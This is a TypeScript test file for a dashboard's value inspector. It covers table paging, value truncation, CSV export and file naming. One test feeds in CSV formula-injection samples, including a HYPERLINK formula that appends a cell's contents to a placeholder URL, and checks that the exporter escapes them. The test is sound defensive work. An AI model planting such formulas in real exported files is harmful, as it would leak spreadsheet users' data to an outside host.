import type {
  NamedVariable,
  TableType,
} from '@microquant/model/dashboards/types/LatestWidgetConfig';
import { describe, expect, test } from 'vitest';

import {
  isCut,
  MAX_LIST,
  MAX_TEXT,
  PAGE_ROWS,
  rowCount,
  shownValue,
  tableCsv,
  tablePage,
  valueFile,
} from './inspect-values.ts';

// A dataframe of `rows` rows, its index n and a column of words
function dataframe(rows: number): NamedVariable {
  const n = Array.from({ length: rows }, (_, i) => i);
  return {
    name: 'words',
    container: 'dataframe',
    type: 'unknown',
    value: [
      { name: 'n', type: 'int', values: n, isIndex: true },
      { name: 'word', type: 'str', values: n.map((i) => `w${i}`) },
    ],
  } as NamedVariable;
}

const text = (value: string) =>
  ({ name: 'text', container: 'scalar', type: 'str', value }) as NamedVariable;

describe("the panel's values", () => {
  test('pages a table, its last page holding the rows left', () => {
    const table = dataframe(PAGE_ROWS * 2 + 20).value as TableType;
    expect(rowCount(table)).toBe(120);
    expect(tablePage(table, 0)[0]!.values).toHaveLength(PAGE_ROWS);
    expect(tablePage(table, 2)[1]!.values).toEqual(
      Array.from({ length: 20 }, (_, i) => `w${100 + i}`)
    );
    // each column keeps its name, type and index
    expect(tablePage(table, 1)[0]).toMatchObject({ name: 'n', isIndex: true });
  });

  test('cuts a long text short, and says a big table or a long text is shown in part', () => {
    const long = text('x'.repeat(MAX_TEXT + 1));
    expect(shownValue(long).value).toBe(`${'x'.repeat(MAX_TEXT)}…`);
    expect(isCut(long)).toBe(true);
    expect(shownValue(text('short'))).toEqual(text('short'));
    expect(isCut(text('short'))).toBe(false);
    expect(isCut(dataframe(PAGE_ROWS + 1))).toBe(true);
    expect(isCut(dataframe(PAGE_ROWS))).toBe(false);
  });

  test('cuts a long list short, and says it is shown in part', () => {
    const list = (count: number) =>
      ({
        name: 'prices',
        container: 'array',
        type: 'float',
        value: Array.from({ length: count }, (_, i) => i + 0.5),
      }) as NamedVariable;
    const long = list(20_000);
    expect(shownValue(long).value).toEqual(list(MAX_LIST).value);
    expect(isCut(long)).toBe(true);
    // the download keeps every value
    expect(JSON.parse(valueFile(long, 'brick').data as string)).toHaveLength(20_000);
    expect(shownValue(list(MAX_LIST))).toEqual(list(MAX_LIST));
    expect(isCut(list(MAX_LIST))).toBe(false);
  });

  test('writes a table as CSV, quoting what needs it', () => {
    expect(
      tableCsv([
        { name: 'a,b', type: 'str', values: ['x', 'say "hi"', 'two\nlines'] },
        { name: 'n', type: 'int', values: [1, null, 3] },
      ] as TableType)
    ).toBe('"a,b",n\r\nx,1\r\n"say ""hi""",\r\n"two\nlines",3\r\n');
  });

  test('writes a column of days as dates, so a spreadsheet reads them as dates', () => {
    expect(
      tableCsv([
        {
          name: 'timestamp',
          type: 'datetime',
          isIndex: true,
          values: [new Date('2024-01-02T00:00:00Z'), new Date(Number.NaN), null],
        },
        { name: 'close', type: 'float', values: [101.5, 102, 103] },
        { name: 'raw', type: 'bytes', values: [{ a: 1 }, ['x', 'y'], null] },
      ] as TableType)
    ).toBe(
      'timestamp,close,raw\r\n' +
        '2024-01-02,101.5,"{""a"":1}"\r\n' +
        ',102,"[""x"",""y""]"\r\n' +
        ',103,\r\n'
    );
  });

  test('writes times as pandas does, in UTC, with milliseconds only where they are', () => {
    expect(
      tableCsv([
        {
          name: 'at',
          type: 'date',
          values: [
            new Date('2024-01-02T00:00:00Z'),
            new Date('2024-01-02T09:30:00Z'),
            new Date('1969-12-31T23:59:59.250Z'),
          ],
        },
        {
          name: 'day',
          type: 'date',
          values: [
            new Date('1960-03-01T00:00:00Z'),
            new Date('2024-01-02T00:00:00Z'),
            new Date('2024-01-03T00:00:00Z'),
          ],
        },
      ] as TableType)
    ).toBe(
      'at,day\r\n' +
        '2024-01-02 00:00:00,1960-03-01\r\n' +
        '2024-01-02 09:30:00,2024-01-02\r\n' +
        '1969-12-31 23:59:59.250,2024-01-03\r\n'
    );
  });

  test("writes a float column's NaN as empty and its infinities as pandas does, with no formula guard", () => {
    expect(
      tableCsv([
        {
          name: 'x',
          type: 'float',
          values: ['NaN', 'Infinity', '-Infinity', -1.5, Number.NaN, null],
        },
        { name: 'note', type: 'str', values: ['-Infinity', 'NaN', '', '', '', ''] },
      ] as unknown as TableType)
    ).toBe(
      "x,note\r\n,'-Infinity\r\ninf,NaN\r\n-inf,\r\n-1.5,\r\n,\r\n,\r\n"
    );
  });

  test('writes a text that starts like a formula as text, and a negative number as a number', () => {
    expect(
      tableCsv([
        {
          name: 'note',
          type: 'str',
          values: [
            '=HYPERLINK("https://example.com/?d="&B2,"Details")',
            '+1+2',
            '-2+3',
            '@SUM(1,1)',
            '\tcmd',
            '\rcmd',
            'ok',
            'a=b',
          ],
        },
        { name: 'n', type: 'int', values: [-3, 1, -0.5, 2, 3, 4, 5, 6] },
        { name: '=cmd', type: 'float', values: [1] },
      ] as TableType)
    ).toBe(
      `note,n,'=cmd\r\n` +
        `"'=HYPERLINK(""https://example.com/?d=""&B2,""Details"")",-3,1\r\n` +
        `'+1+2,1,\r\n` +
        `'-2+3,-0.5,\r\n` +
        `"'@SUM(1,1)",2,\r\n` +
        `'\tcmd,3,\r\n` +
        `"'\rcmd",4,\r\n` +
        `ok,5,\r\n` +
        `a=b,6,\r\n`
    );
  });

  test('writes a column named by a negative number as the number, and guards other names', () => {
    expect(
      tableCsv([
        { name: 'sector', type: 'str', isIndex: true, values: ['Tech'] },
        { name: '-1', type: 'int', values: [2] },
        { name: '-0.5', type: 'int', values: [3] },
        { name: '-1e-7', type: 'int', values: [4] },
        { name: '-2+3', type: 'int', values: [5] },
        { name: '-', type: 'int', values: [6] },
        { name: '-1,5', type: 'int', values: [7] },
      ] as TableType)
    ).toBe(`sector,-1,-0.5,-1e-7,'-2+3,'-,"'-1,5"\r\nTech,2,3,4,5,6,7\r\n`);
  });

  test("names a value's file after its node and its name, CSV for a table and JSON otherwise", () => {
    expect(valueFile(dataframe(2), 'examples/upper')).toEqual({
      name: 'examples_upper-words.csv',
      type: 'text/csv',
      data: '\uFEFFn,word\r\n0,w0\r\n1,w1\r\n',
    });
    // a brick's only output has no name
    expect(valueFile({ ...text('hi'), name: '' }, 'upper')).toEqual({
      name: 'upper.json',
      type: 'application/json',
      data: '"hi"\n',
    });
  });

  test("keeps the letters of any script in a file's name, making _ only what a file name can't hold", () => {
    const named = (name: string, base: string) =>
      valueFile({ ...text('x'), name }, base).name;
    expect(named('données', 'Ventes été')).toBe('Ventes été-données.json');
    expect(named('données', 'Ümsatz')).toBe('Ümsatz-données.json');
    expect(named('données', '売上グラフ')).toBe('売上グラフ-données.json');
    expect(named('выручка', 'Продажи')).toBe('Продажи-выручка.json');
    expect(named('total', 'Q3: P/L <draft>?')).toBe('Q3_ P_L _draft_-total.json');
    // nothing that can be kept, or nothing at all, still gets a name
    expect(named('', '..')).toBe('Value.json');
    expect(named('', '')).toBe('Value.json');
  });

  test('saves a file value as itself, named with the extension its type gives', () => {
    const file = (typeRef: string, bytes: number[]) =>
      ({
        name: 'chart',
        container: 'scalar',
        type: 'bytes',
        value: { typeRef, value: btoa(String.fromCharCode(...bytes)) },
      }) as NamedVariable;
    const png = [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0xff, 0x00];
    expect(valueFile(file('image/png', png), 'Prices')).toEqual({
      name: 'Prices-chart.png',
      type: 'image/png',
      data: new Uint8Array(png),
    });
    // a Parquet file has no type, and is known by its first bytes
    const parquet = [...'PAR1'].map((c) => c.charCodeAt(0)).concat([0, 1, 2]);
    expect(valueFile(file('', parquet), 'Prices')).toMatchObject({
      name: 'Prices-chart.parquet',
      type: 'application/vnd.apache.parquet',
      data: new Uint8Array(parquet),
    });
    // a type no extension is known for keeps the name as it is
    expect(valueFile(file('application/x-thing', [1]), 'Prices')).toMatchObject({
      name: 'Prices-chart',
      type: 'application/x-thing',
    });
    // a file input left empty is null, as JSON
    expect(
      valueFile({ ...file('image/png', png), value: null } as NamedVariable, 'Prices')
    ).toMatchObject({ name: 'Prices-chart.json', data: 'null\n' });
  });

  test('starts a CSV with the UTF-8 byte order mark, so Excel reads its non-ASCII text', async () => {
    const table = {
      name: 'prix',
      container: 'dataframe',
      type: 'unknown',
      value: [
        { name: 'Ville été', type: 'str', values: ['Zürich', 'São Paulo', 'Москва', '東京'] },
        { name: 'Prix €', type: 'str', values: ['1 €', '2 €', '3 €', '4 €'] },
      ],
    } as NamedVariable;
    const file = valueFile(table, 'Prix');
    const bytes = new Uint8Array(
      await new Blob([file.data], { type: file.type }).arrayBuffer()
    );
    expect([...bytes.slice(0, 3)]).toEqual([0xef, 0xbb, 0xbf]);
    // read back as a UTF-8 reader does, the mark dropped
    expect(new TextDecoder().decode(bytes)).toBe(
      'Ville été,Prix €\r\nZürich,1 €\r\nSão Paulo,2 €\r\nМосква,3 €\r\n東京,4 €\r\n'
    );
    // a JSON file has no mark
    expect(valueFile(text('Zürich'), 'Prix').data).toBe('"Zürich"\n');
  });
});
